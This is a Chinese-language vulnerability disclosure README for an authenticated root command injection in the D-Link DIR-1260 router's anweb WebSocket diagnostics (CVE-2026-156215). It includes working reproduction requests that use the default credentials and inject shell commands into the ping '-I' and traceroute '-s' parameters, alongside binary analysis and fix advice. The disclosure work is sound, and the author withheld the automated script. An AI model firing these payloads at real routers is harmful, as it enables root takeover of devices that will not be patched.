# D-Link DIR-1260 anweb sysutils 命令注入复现

## —— 已获 CVE-2026-156215（与 CVE-2026-135788 同源代码）

> [English](README.md) | **中文**

> **本漏洞已获独立 CVE：CVE-2026-156215**（VulDB，VDB-461983，2026-12-20 发布）。它与 CVE-2026-135788（DIR-X1860，2026-11-24）、CVE-2026-138102（DIR-620S，2026-11-29）属于**同一 `anweb` 代码路径**（同一代码基、按型号重编译）。本文记录 **DIR-1260 4.5.2 (NON4RU)** 上的验证与复现，并说明其与上述 CVE 的同源关系。

| 项目 | 内容 |
|---|---|
| 漏洞 | `anweb` `sysutils` 命令注入（ping `-I` / traceroute `-s` 未校验） |
| 本文型号 | D-Link DIR-1260 4.5.2（`DIR_1260_MT7621D_NON4RU`，build 2026-06-19） |
| 本文 CVE | **CVE-2026-156215**（VulDB，VDB-461983，2026-12-20） |
| 同源代码 | CVE-2026-135788（DIR-X1860 4.5.2）；CVE-2026-138102（DIR-620S 4.0.2） |
| 本文定位 | 已获独立 CVE；与 CVE-2026-135788 同源代码（同一 anweb 代码基、不同型号） |
| 验证方式 | FirmAE + `qemu-system-mipsel` 全系统模拟，`uid=0(root)` |
| CVSS | 9.9 Critical（CVSS 3.1）/ 9.4（CVSS 4.0） |

---

## 受影响版本

| 版本 | 状态 | 验证方式 |
|---|---|---|
| **4.5.2**（`DIR_1260_MT7621D_NON4RU`，2026-06-19） | **受影响** | 动态验证：`uid=0(root)` |
| 4.0.7（`DIR_1260_MT7621D`，2026-02-20） | 未验证 | 未测试；推测同源，未确认 |
| 4.0.1（`DIR_1260_MT7621D`，2021-08-13） | 未验证 | 未测试；推测同源，未确认 |

本文只对 **4.5.2 NON4RU** 做了动态验证。更低版本是否同样受影响未逐一确认，不应据此扩大受影响范围。

固件信息：

| 版本 | SHA-256 |
|---|---|
| 4.5.2 NON4RU | `a7455b914543860feb722b982a7afc510d3857575acace4774b7801cd037e3a3` |

- 文件：`DIR_1260_MT7621D_NON4RU_4.5.2_release.bin`
- 大小：15,054,697 字节
- 来源：<https://ftp.dlink.ru/pub/Router/DIR-1260/Firmware/>
- 组件：`/usr/sbin/anweb`
- anweb MD5：`34681cbe17522629f0ac012d14e7f62d`
- anweb 大小：196,948 字节

---

## 漏洞详情

D-Link 的 `anweb` Web 管理服务通过 WebSocket 端点 `/websocket` 提供网络诊断功能（ping / traceroute / iperf），协议前缀为 `sysutils:`。

`anweb` 中处理 traceroute 与 ping 的两个函数 `action_traceroute` 与 `action_ping` 都实现了一对循环：一个负责**校验用户提交的参数**，另一个负责**拼接最终的命令行字符串**。两个循环覆盖的参数集合不一致——校验环节覆盖了数值型选项，却遗漏了「源地址 / 源接口」选项：

| 处理函数 | 地址 | 已校验参数 | 遗漏参数 |
|---|---|---|---|
| `action_ping` | `0x00421af0` | `host`、`action`、`-c`、`-s`、`-W` | **`-I`** |
| `action_traceroute` | `0x00422120` | `host`、`action`、`-q`、`-m`、`-w` | **`-s`** |

被遗漏的参数值经**零过滤**的字符串拼接函数 `str_add_with_end`（`0x00407000`）以 `" -X " + 原始值` 的形式直接拼入命令行，最终由 `action_work_handler`（`0x00421880`）执行：

```c
snprintf(buf, strlen(cmd) + 0x1c, "%s%s", "unset DEUTERON_SERVICE_ID; ", cmd);
popen(buf, "r");        /* → /bin/sh -c，以 root 权限运行 */
```

`popen` 是整个 `anweb` 二进制中唯一的调用点，命令执行结果按行封装为 `{"message":"<行>"}` 经 WebSocket 回传，构成一个**带回显的命令执行通道**。

### 调用链唯一性

经二进制层面逐条验证，抵达该 `popen` 的路径有且仅有一条：

```text
websocket_data_handler  @0x00420f54
  └→ action_handler     @0x00421260   （全二进制仅被引用 1 次，位于 0x0042118c）
       ├→ check_auth()                  ← 鉴权检查
       └→ action_ping / action_traceroute / action_iperf
            └→ action_work_handler      （仅被上述 3 个函数引用）
                 └→ popen()             （全二进制唯一调用点）
```

不存在其他 HTTP 端点或替代入口可绕过 `check_auth` 抵达 `popen`。

### 这是官方协议字段

厂商自带的 Web 前端确认 `-s` 与 `-I` 是真实协议字段，而非无用代码：

```javascript
/* srv/anweb/apps/admin/pages/system/traceroute/dsysinit/index.js */
if (params.ipAddress) load.params["-s"] = params.ipAddress;

/* srv/anweb/apps/admin/pages/system/ping/dsysinit/index.js */
if (params.ipAddress) load.params["-I"] = params.ipAddress;
```

前端从设备自身 IP 下拉列表取值；后端从未对该值做校验。

---

## 前提条件

1. **有效管理员会话**：浏览器 Cookie 中的 `DMSD-Access-Token`，由 `POST /login?` 下发。
   - 出厂固件接受默认口令 `admin`/`admin`；实际部署是否成立取决于用户是否改过密码。
   - 即便口令已修改，本漏洞仍是有效的**认证后**命令注入。
2. **WebSocket 可达**：默认 Web 管理面仅 LAN 可达；如果开启远程管理或做了端口映射，则可从 WAN 访问。
3. **单条 WebSocket 消息 ≤128 字节**：`websocket_data_handler` 中存在 `if (0x80 < len) return 0;`，超长消息会被直接丢弃，看起来像“注入失败”。

---

## 复现步骤

环境：FirmAE + `qemu-system-mipsel`（malta）加载厂商固件；固件完整启动后 `anweb -m 80 -i 81`、`deuteron`(dmsd)、`d_init`、`dnsmasq` 等进程正常运行；guest `br0 = 192.168.0.1`。

### 第 1 步：登录，取得会话令牌

```http
POST /login?
Content-Type: application/json

{"login":"admin","password":"admin","staysigned":false}
```

返回：

```json
{"id":1,"result":{"Status":0,"AccessTimeout":300,
  "AccessToken":"<LAB_ACCESS_TOKEN>",
  "RefreshToken":"..."}}
```

### 第 2 步：建立 WebSocket

连接 `ws://192.168.0.1/websocket`，请求头带：

```text
Cookie: DMSD-Access-Token=<LAB_ACCESS_TOKEN>
```

握手后先发送 `init 1`，随后发送 `sysutils:<JSON>`。

### 第 3 步：对照组——已校验参数

对已纳入校验集的 `-c` 发送同样的注入载荷：

```text
sysutils:{"method":"ping","params":{"host":"127.0.0.1","-c":";echo PWNED"}}
```

返回：

```json
{"error":{"message":"incorrect_params"}}
```

`-c` 被 `is_numeric` 校验拒绝。

### 第 4 步：注入 traceroute 的 `-s`

```text
sysutils:{"method":"traceroute","params":{"host":"127.0.0.1","-s":";id"}}
```

返回：

```json
{"method":"traceroute","result":{"message":"uid=0(root) gid=0(root) groups=0(root)\n"}}
```

### 第 5 步：注入 ping 的 `-I`

```text
sysutils:{"method":"ping","params":{"host":"127.0.0.1","-I":";id"}}
```

返回：

```json
{"method":"ping","result":{"message":"uid=0(root) gid=0(root) groups=0(root)\n"}}
```

### 第 6 步：写文件，确认执行身份

```text
sysutils:{"method":"traceroute","params":{"host":"127.0.0.1","-s":";touch /tmp/PWNED_E2E"}}
sysutils:{"method":"traceroute","params":{"host":"127.0.0.1","-s":";ls -l /tmp/PWNED_E2E"}}
```

返回：

```text
-rw-r--r--    1 root     root             0 /tmp/PWNED_E2E
```

属主为 `root:root`，证明命令以 root 身份执行。

### 关键对比

| 参数 | 结果 | 说明 |
|---|---|---|
| `-c` → `;echo PWNED` | `incorrect_params` | 有校验，载荷被挡住 |
| `-s` → `;id` | `uid=0(root)` | 无校验，命令执行 |
| `-I` → `;id` | `uid=0(root)` | 无校验，命令执行 |

同一个载荷 `;...` 打在 `-c` 上被拒、打在 `-s`/`-I` 上执行成功——这正是「校验列表不完整」的根因，而不是“服务器本来就什么命令都跑”。

> 本文包含完整的请求与输出；一键脚本与分步说明保留在实验环境中，未随仓库发布。

---

## 代码分析

### `action_ping` 与 `action_traceroute` 的校验集

两者都采用“先校验、后拼接”的结构，但两个循环覆盖的参数集合不一致。下面以 `action_ping` 为例（伪代码）：

```c
/* ① 校验循环：只覆盖 host / action / -c / -s / -W */
for (i = 0; i < n; i++) {
    if (!strcmp(key[i], "host"))    { /* is_valid_host */ }
    else if (!strcmp(key[i], "action")) { /* ... */ }
    else if (!strcmp(key[i], "-c")) { /* is_numeric */ }
    else if (!strcmp(key[i], "-s")) { /* is_numeric */ }
    else if (!strcmp(key[i], "-W")) { /* is_numeric */ }
    /* 没有 "-I" 分支 */
}

/* ② 拼接循环：把请求里的所有键值拼进命令行 */
for (i = 0; i < n; i++)
    str_add_with_end(cmd, key[i], val[i]);   /* " -I " + 原始值 */
```

`action_traceroute` 同理：校验循环覆盖 `host` / `action` / `-q` / `-m` / `-w`，没有 `-s` 分支；拼接循环仍然会把 `-s` 拼进去。

### 最终执行点

```c
snprintf(buf, strlen(cmd) + 0x1c, "%s%s", "unset DEUTERON_SERVICE_ID; ", cmd);
popen(buf, "r");
```

`popen` 等价于 `/bin/sh -c <buf>`，因此 `-s` / `-I` 里的 `;` 会终止原诊断命令，执行后面的任意命令。

### 鉴权检查

`action_handler` 在处理 `sysutils:` 请求前会调用 `check_auth(get_dmsd_context(conn, 1))`：

- `get_dmsd_context` 从请求头读取 `Cookie`，取出 `DMSD-Access-Token`，通过 `d_jrpcapi_set_auth` 建立后端会话；
- `check_auth` 再以该会话查询配置项 `Device.Users.CurrentUser`，仅当返回非空字符串时放行，否则返回 `{"error":{"message":"auth_error"}}`。

因此本文漏洞是**认证后**命令注入；默认口令只是降低了取得会话的门槛，不是漏洞根因。

---

## 影响

- **权限**：具备管理员会话的攻击者可以 root 身份执行任意系统命令。
- **机密性**：可读取 `/etc/shadow`、设备配置、账号、Wi-Fi 口令、VPN 密钥等。
- **完整性**：可修改网络配置、写入文件、植入持久化后门、替换固件。
- **可用性**：可终止进程、重启设备、破坏服务，甚至刷砖。
- **横向**：可把设备作为 LAN 内的跳板。

在出厂默认口令 `admin`/`admin` 仍生效的设备上，前置条件实际退化为“能访问管理面”，风险接近未认证远程命令执行。

---

## CVSS v3.1

与 CVE-2026-135788 保持一致：

```text
CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H
Base Score: 9.9 (Critical)
```

CVSS 4.0：

```text
CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:H/VA:H/SC:H/SI:H/SA:H
Base Score: 9.4 (Critical)
```

| 指标 | 值 | 说明 |
|---|---|---|
| AV | N | Web 管理面可通过网络访问（默认 LAN；远程管理/端口映射时 WAN） |
| AC | L | 一个 WebSocket 消息即可触发，无额外竞争条件 |
| PR | L | 需要一个管理员会话；出厂默认口令使门槛很低 |
| UI | N | 不需要用户交互 |
| S | C | `anweb` 内的命令以 root 执行，影响整个设备 OS，超出 Web 组件本身的安全域 |
| C / I / A | H / H / H | root 命令执行 |

说明：

- 如果坚持认为 `anweb` 与设备 OS 属于同一安全域，用 `S:U` 会得到 **8.8**；但同源 CVE-2026-135788 采用的是 `S:C` / 9.9，本文与之对齐。
- 如果把出厂默认口令视为“未认证”（`PR:N`），`S:C` 下是 **10.0**，`S:U` 下是 **9.8**；本文不采用这一口径，仍按认证后 `PR:L` / `S:C` 计 9.9。

---

## 披露状态与本文定位

| 日期 | 事项 |
|---|---|
| 2026-10-13 | 在 DIR-1260 4.5.2 NON4RU 上完成独立复现 |
| 2026-10-17 | 公开的 DIR-X1860 同源 write-up（非本文作者） |
| 2026-11-24 | CVE-2026-135788 发布（VulDB CNA，VDB-442751） |
| 2026-11-29 | CVE-2026-138102 发布（DIR-620S，同 anweb 家族） |
| 2026-12-19 | 向 VulDB 提交 DIR-1260 复现（Submit #1140144） |
| 2026-12-20 | **CVE-2026-156215 发布**（VulDB，VDB-461983） |

本文对应的漏洞已获独立编号 **CVE-2026-156215**。它与 CVE-2026-135788 属于同一 `anweb` 代码路径，本文在如实说明这层同源关系的前提下，提供 DIR-1260 上的独立验证证据。

DIR-1260 已 EOL：

- 全球：2024-03-31 停止支持；
- 中国区：2021-02-10 停止服务；
- 俄罗斯区仍有 4.5.x 固件发布（本文使用的 4.5.2 即来自 D-Link 俄罗斯镜像）。

因此厂商修复预期很低；建议按“已停止支持设备”处理（隔离、替换）。

---

## 与公开漏洞的关系

| CVE | 型号 / 版本 | 组件 / 参数 | 与本文的关系 |
|---|---|---|---|
| 本文漏洞（**CVE-2026-156215**） | DIR-1260 4.5.0 / 4.5.1 / 4.5.2 | `anweb` `action_ping`/`action_traceroute`，`-I` / `-s` | **本文主体**；与 CVE-2026-135788 同源代码，独立编号 |
| **CVE-2026-135788** | DIR-X1860 4.5.2 | `anweb` `sysutils`，`-I` / `-s` | **同源代码**；同一 `anweb` 代码基，不同型号 |
| **CVE-2026-138102** | DIR-620S 4.0.2 | `anweb` Diagnostic Handler，参数 `I` | 同 anweb 家族；不同型号/版本 |
| CVE-2022-50596 | DIR-1260 ≤ v1.20B05 | `GetDeviceSettings` 的 `SetDest` / `Dest` / `Target` | 同型号，但组件、入口、根因均不同 |
| CVE-2023-44415 | DIR-1260 / DIR-2150 | Telnet CLI 命令注入 | 不同入口（TCP 23），不同组件 |
| CVE-2026-4627 | DIR-825 / DIR-825R | `libdeuteron_modules.so` 的 NTP 处理 | 同 deuteron 平台，不同组件/函数 |

结论：**DIR-1260 上的漏洞与 CVE-2026-135788 属于同一条 `anweb` 代码路径**（同一代码基、按型号重编译）。二者被 VulDB 分别编号为 CVE-2026-156215 与 CVE-2026-135788；本文的价值是提供 DIR-1260 型号上的独立验证证据。

### 同源判定：二进制对比

为了确认“同源但非同一二进制”，对公开的 DIR-X1860 4.5.2 固件提取 anweb，与 DIR-1260 4.5.2 对比：

| | DIR-1260 4.5.2 | DIR-X1860 4.5.2 |
|---|---|---|
| anweb MD5 | `34681cbe17522629f0ac012d14e7f62d` | `fb34cdc58de9a93313a3e709372f2a26` |
| 大小 | 196,948 B | 198,160 B |
| `action_ping` 大小 | 1584 B | 1544 B |
| `action_traceroute` 大小 | 1584 B | 1544 B |
| `action_work_handler` 大小 | 612 B | 608 B |
| `action_handler` 大小 | 872 B | 868 B |
| `sysutils:` / ` -I ` / ` -s ` / `is_numeric` / `incorrect_params` / `unset DEUTERON_SERVICE_ID` | 全部存在 | 全部存在 |

结论：不是同一个二进制，但是同一套 `anweb` 代码、同一条漏洞路径，只是按型号重新编译，函数大小只差几十字节。这与 VulDB 分别给出 CVE-2026-156215（DIR-1260）与 CVE-2026-135788（DIR-X1860）两个编号的事实一致：两份固件共享漏洞代码，但为不同型号。

---

## 修复建议

1. **补全校验集**：在 `action_ping` 中为 `-I`、`action_traceroute` 中为 `-s` 增加校验，复用已有的 `is_valid_host`（白名单 `[A-Za-z0-9._-]`）。
2. **改为白名单式参数处理**：不要依赖“逐项列举需校验的参数”，对所有将拼入命令行的参数统一施加校验，避免新增选项时再次遗漏。
3. **消除 shell 调用**：改用 `execve` 传参数组，从根本上消除命令注入面，而不是继续拼接字符串。
4. **降低权限**：`anweb` 以 root 运行；建议降低守护进程权限，把网络诊断交给最小权限的辅助进程。
5. **设备层面**：DIR-1260 已 EOL，无法期待官方修复；建议隔离管理面、关闭远程管理、替换设备。

---

## 关键程序地址

以下地址基于 `DIR_1260_MT7621D_NON4RU_4.5.2` 的 `anweb`（MD5 `34681cbe17522629f0ac012d14e7f62d`）。

| 地址 | 对象 | 说明 |
|---|---|---|
| `0x00420e1c` | `websocket_connect_handler` | WebSocket 连接处理 |
| `0x00420f54` | `websocket_data_handler` | 数据帧处理；含 `if (0x80 < len) return 0;` |
| `0x00421260` | `action_handler` | `sysutils:` 分发；调用 `check_auth` |
| `0x0040e14c` | `check_auth` | 鉴权检查 |
| `0x00421af0` | `action_ping` | ping 处理；漏校验 `-I` |
| `0x00422120` | `action_traceroute` | traceroute 处理；漏校验 `-s` |
| `0x004227a8` | `action_iperf` | iperf 处理 |
| `0x00421880` | `action_work_handler` | 命令执行包装 |
| `0x00421934` | `action_work_handler+0xB4` | `popen` 调用点 |
| `0x00407000` | `str_add_with_end` | 无过滤字符串拼接 |
| `0x004215d0` | `is_valid_host` | 主机名白名单校验 |
| `0x0042ba14` | 字符串 `-I` | ping 参数名 |
| `0x0042b9e0` | 字符串 `-s` | traceroute 参数名 |
| `0x0042ba18` | 字符串 ` -I ` | 拼接前缀 |
| `0x0042ba04` | 字符串 ` -s ` | 拼接前缀 |

---

## 参考

- CVE-2026-156215（本文，VulDB VDB-461983）：<https://vuldb.com/vuln/461983>
- CVE 官方记录：<https://www.cve.org/CVERecord?id=CVE-2026-156215>
- NVD：<https://nvd.nist.gov/vuln/detail/CVE-2026-156215>
- CVE-2026-135788（DIR-X1860，同源代码）：<https://vuldb.com/vuln/442751>
- DIR-1260 固件来源：<https://ftp.dlink.ru/pub/Router/DIR-1260/Firmware/>
